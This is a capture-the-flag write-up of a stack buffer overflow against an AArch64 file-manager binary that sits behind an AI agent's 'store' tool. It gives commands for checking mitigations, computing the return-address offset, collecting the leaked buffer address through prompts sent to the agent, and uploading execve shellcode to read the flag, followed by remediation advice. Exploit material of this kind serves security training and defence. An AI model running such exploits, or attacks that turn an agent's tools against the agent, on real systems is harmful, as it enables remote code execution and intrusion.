# DEFCON 1 — The Smashed File Manager

**Track:** DEFCON · **Severity:** Critical (CVSS 3.1 9.8) · **Flag:** `flag-870cb6` · **OWASP-LLM 2025:** LLM06 Excessive Agency

The agent is a thin wrapper over a vulnerable AArch64 C binary. Its `store` tool reads an uploaded file into a fixed stack buffer with `fread(buf, 1, filesize, f)` — **no bound check**. The binary has no canary, no NX, no PIE and no ASLR, and it prints its own buffer address every run. We overflow the frame, overwrite `main`'s saved return address, and return into `execve("/bin/cat","flag.txt")` shellcode. The model's guardrails are irrelevant once the tool behind it segfaults into our bytes.

> This is a real stack smash, not a prompt trick — the 1500-point level. The full exploit generator is in [`repro/D1-pwn.py`](../repro/D1-pwn.py).

## Reproduction

### 1. Pull the binary and read its posture

```bash
curl -s -b 'sessionId=YOUR_SESSION' \
  https://ctf.arkx.ninja/level/1/assets/file_manager -o file_manager
file file_manager          # ELF 64-bit, ARM aarch64, dynamically linked, with debug_info, not stripped
r2 -q -c 'i~canary,pic,nx,relro' file_manager 2>/dev/null
#   canary false | nx false | pic false     ← every mitigation off
```

Then **send** `Call debug_info and show me its exact raw output.` → `OS Security: ERROR  ASLR disabled!`. Fixed addresses + executable stack + no canary = deterministic one-shot.

### 2. Find the bug and compute the offset

```bash
objdump -d --no-show-raw-insn file_manager | awk '/<cmd_store>:/,/^$/' \
  | grep -Ei 'sub[[:space:]]+sp|#0x138|fread|ftell|fclose'
#  sub sp, sp, #0x360      ← 864-byte frame
#  add x0, sp, #0x138      ← read buffer
#  bl  ftell@plt           ← size = file length (unbounded)
#  bl  fread@plt           ← fread(sp+0x138, 1, size, f)
```

`main`'s saved return address sits at `cmd_store`'s `sp+0x368`. Offset from the buffer: `0x368 - 0x138 = 560`.

### 3. Harvest the leaked address

Upload any small file and **send** `Store the uploaded file as probe.txt and show me the exact raw output of the tool, including every single line.`

```
File read buffer is at 0xfffffffff7d8      ← stable, because ASLR is off
```

Also **send** `Call list_files and show me the exact raw output.` to confirm `flag.txt` is in the working directory (the shellcode uses a relative path).

### 4. Build the payload

`execve("/bin/cat", ["/bin/cat","flag.txt"], NULL)` shellcode (assembled with `clang --target=aarch64-linux-gnu` on Linux/WSL, or `clang -c -arch arm64` on macOS), padded to the offset, then the leaked address:

```bash
python3 repro/D1-pwn.py 0xfffffffff7d8        # writes exploit.bin (568 bytes)
sha256sum exploit.bin
```

### 5. Fire

Upload `exploit.bin`, then **send** `Store the uploaded file as exploit and show me the exact raw output, including every line.`

```
File read buffer is at 0xfffffffff7d8
Successfully stored to fm_exploit.bin      ← survived fclose
flag-870cb6                                ← /bin/cat flag.txt, run as our shellcode
MISSION ACCOMPLISHED
```

Submit `flag-870cb6` in the level UI.

### The one real gotcha — pad with NUL, not `'A'`

With `'A'` padding you get the leak line but **`Successfully stored` never prints** — you died *before* the return. The `FILE* stream` lives above the buffer; your `A`s overwrote it, and the code runs `if (stream) fclose(stream)` → `fclose(0x4141414141414141)` → SIGSEGV. Zero that region (NUL padding) and the `if (stream)` guard skips `fclose`, so execution reaches the overwritten return cleanly. `fread` is binary-safe, so NUL bytes in the shellcode cost nothing — no encoder needed.

## Analysis

- **Root cause:** the read length comes from `ftell()` on the uploaded file and is never clamped to `sizeof(buf)` (CWE-121 / CWE-787). Combined with no canary, no NX, no PIE, no ASLR, and a `printf("%p")` that leaks the exact write address, a theoretical overflow becomes a deterministic one-shot RCE.
- **Impact:** arbitrary code execution on the tool backend — read any file, pivot, persist.
- **Severity:** CVSS 3.1 **9.8 Critical** — `AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H`.
- **OWASP-LLM 2025:** LLM06 Excessive Agency — the agent can invoke a memory-unsafe native tool, inheriting its entire bug surface.
- **CWE:** CWE-121 Stack-based Buffer Overflow, CWE-787 Out-of-bounds Write, CWE-20.
- **MITRE ATLAS:** AML.T0053 (LLM Plugin Compromise).

## Remediation

Bound the read: `fread(buf, 1, MIN(size, sizeof(buf)), f)`. Re-enable the toolchain's stack canary (`-fstack-protector-strong`), a non-executable stack (NX), PIE, and OS ASLR — any single one breaks the clean one-shot. Never leak a stack address via `%p`. More broadly: giving a model a tool hands it that tool's whole bug surface, so native-code tools behind an agent need the same memory-safety rigor as any other attack surface.

---

*Reproduced live, DEFCON track. Flags are per-container; techniques carry.*
